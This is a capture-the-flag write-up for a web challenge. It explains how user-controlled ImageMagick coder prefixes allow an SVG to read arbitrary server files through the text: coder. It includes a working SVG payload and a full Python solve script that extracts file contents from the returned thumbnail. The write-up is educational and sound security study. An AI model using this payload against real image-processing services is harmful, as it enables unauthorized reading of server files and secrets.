# Kobeni's Dashboard · web · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{Iv3_n3v3r_been_T0_sch00l_3ithEr}`

## Challenge

> Kobeni's been tasked with cataloging devil sighting evidence through Public Safety's new imaging system, but rumor has it that contract information between the Chainsaw Devil & Denji are buried somewhere in the classified archive. Report back your findings.

Remote: `https://sj20riah2597.boroctf.com/`

No handout files — remote/description-only challenge.

## Recon

The site exposes a single file-upload form (`POST /upload`, multipart field `file`). Submitting any image returns an HTML page (`success.html`) embedding a base64-encoded thumbnail PNG in a `data:image/png;base64,…` `<img>` tag.

The response header `X-Processor: ImageMagick/unknown` immediately reveals the back-end: the server is calling **ImageMagick `convert`** to produce the thumbnail.

Reading the Flask upload handler (recovered later via the same bug) showed the critical logic:

```python
filename = os.path.basename(f.filename)
upload_path = os.path.join('/tmp/uploads', filename)
f.save(upload_path)
ext = os.path.splitext(filename)[1].lower().lstrip('.')
input_arg = '{}:{}'.format(ext, upload_path) if ext else upload_path  # extension → IM coder
subprocess.run(['convert', input_arg, thumb_path], timeout=15, check=False)
# thumbnail bytes → 'data:image/png;base64,'+b64 returned in success.html
```

The file extension is fed directly into the `EXT:path` coder-prefix syntax that ImageMagick uses to force a specific input coder — making it **fully attacker-controlled**.

## Vulnerability / key insight

**ImageMagick coder abuse (arbitrary file read via the `text:` coder).**

ImageMagick has a large number of built-in "coders" that can read from sources beyond ordinary image files. The `text:` coder reads a plain-text file and renders it as a bitmap (monospaced font, white background). Because the server uses the uploaded filename's extension to pick the coder — without any allow-list — an attacker can:

1. Upload a file with extension `.svg`, forcing the `svg:` coder.
2. Inside the SVG, embed an `<image xlink:href="text:/path/to/any/file"/>` element.
3. When ImageMagick renders the SVG it follows the `text:` href and **rasterises the target file's text contents into the returned PNG thumbnail**.

The result is an arbitrary server-side file read with the output exfiltrated as pixels in the response image — no network egress needed.

This is a classic **ImageMagick SSRF-via-coder** pattern (related to the old ImageTragick family but distinct: no `url:` or `https:` needed, just the `text:` coder which reads the local filesystem). It works whenever:
- The server passes an attacker-controlled coder prefix to `convert`, **and**
- The `text:` coder is enabled (it is in default ImageMagick builds).

## Exploitation

### Step 1 — craft the exploit SVG

Upload a file named `r.svg` whose content is:

```xml
<svg width="4000" height="5000" xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink">
  <image width="4000" height="5000" xlink:href="text:/flag.txt"/>
</svg>
```

The large canvas (`4000×5000`) is intentional — the `text:` coder scales the rendered text to fill the `<image>` element's bounding box, so a big canvas produces large, crisp glyphs (≈80 px tall) rather than tiny unreadable characters.

### Step 2 — decode the 16-bit PNG

ImageMagick returns the thumbnail as a **16-bit grayscale PNG** (PIL mode `I;16`). A naïve call to `.convert('L')` collapses it to near-blank because text pixels land at `≈65500` (near-white) while the background is `65535` (white). The correct approach is to threshold on the raw `uint16` array:

```python
import numpy as np
from PIL import Image
from io import BytesIO

a = np.array(Image.open(BytesIO(png))).astype(np.float32)  # values 0–65535
mask = a < 60000          # text pixels are darker than background
o = np.where(a < 60000, 0, 255).astype(np.uint8)           # binarise
```

### Step 3 — read the flag

With a 4000×5000 canvas and `/flag.txt` content, the flag text renders as a single crisp line of large glyphs. Cropping the non-white bounding box and viewing the result directly gives the flag — no OCR needed.

### Full solve script (`reader16.py`)

```python
#!/usr/bin/env python3
"""Render a file via text: coder, 16-bit aware, binarize, save croppable PNG."""
import base64, re, sys, warnings, requests, numpy as np
from io import BytesIO
from PIL import Image
warnings.filterwarnings("ignore")

URL = "https://sj20riah2597.boroctf.com/upload"

def post_svg(svg):
    r = requests.post(URL, files={"file": ("r.svg", svg, "image/svg+xml")},
                      verify=False, timeout=90)
    m = re.search(rb'data:image/png;base64,([A-Za-z0-9+/=]+)', r.content)
    if not m:
        return None, r
    return base64.b64decode(m.group(1)), r

def render(path, w=1700, h=2600):
    svg = (f'<svg width="{w}" height="{h}" xmlns="http://www.w3.org/2000/svg" '
           f'xmlns:xlink="http://www.w3.org/1999/xlink">'
           f'<image width="{w}" height="{h}" xlink:href="text:{path}"/></svg>')
    return post_svg(svg)

def to_bin(png, out):
    a = np.array(Image.open(BytesIO(png))).astype(np.float32)
    mask = a < 60000
    if not mask.any():
        print("  [blank]"); return None
    ys = np.where(mask.any(axis=1))[0]
    xs = np.where(mask.any(axis=0))[0]
    o = np.where(a < 60000, 0, 255).astype(np.uint8)
    c = o[max(0, ys.min()-5):ys.max()+5, max(0, xs.min()-5):xs.max()+5]
    Image.fromarray(c).save(out)
    print(f"  text rows {ys.min()}-{ys.max()} cols {xs.min()}-{xs.max()} -> {out} {c.shape}")
    return c

if __name__ == "__main__":
    path = sys.argv[1]
    out  = sys.argv[2] if len(sys.argv) > 2 else "o.png"
    w    = int(sys.argv[3]) if len(sys.argv) > 3 else 1700
    h    = int(sys.argv[4]) if len(sys.argv) > 4 else 2600
    png, resp = render(path, w, h)
    print("status", resp.status_code, "png", len(png) if png else None)
    if png:
        to_bin(png, out)
```

Run as:

```
python3 reader16.py /flag.txt flag_HQ.png 4000 5000
```

The output PNG contains the flag text rendered in large white-on-black glyphs, directly readable.

### Gotchas encountered (first attempt failures)

| Gotcha | Symptom | Fix |
|---|---|---|
| 16-bit PNG output | `PIL.convert('L')` gives near-blank image | Threshold raw `uint16` at `<60000` |
| Small canvas | Text renders tiny, illegible | Use `w=4000, h=5000` |
| `text:` pagination | Long files clip after page 1 | Use scene selector `text:/app/app.py[1]` for later pages |

## Flag & lesson

```
boroCTF{Iv3_n3v3r_been_T0_sch00l_3ithEr}
```

**Why it worked:** The server blindly forwarded the uploaded filename's extension as an ImageMagick coder prefix. There is no allow-list — extension `svg` selects the `svg:` coder, which in turn follows `<image xlink:href="…">` hrefs including the `text:` coder, which reads arbitrary local files. The exfiltration channel is the thumbnail PNG returned in every response.

**Lesson:** When an image-processing endpoint passes user-controlled input to `convert`'s coder-prefix position, treat it as a full SSRF/file-read. Always check response headers for `X-Processor`/`Server` leaks. ImageMagick's `text:`, `label:`, and `pango:` coders all read from the local filesystem and can be chained through `svg:` in exactly this way.
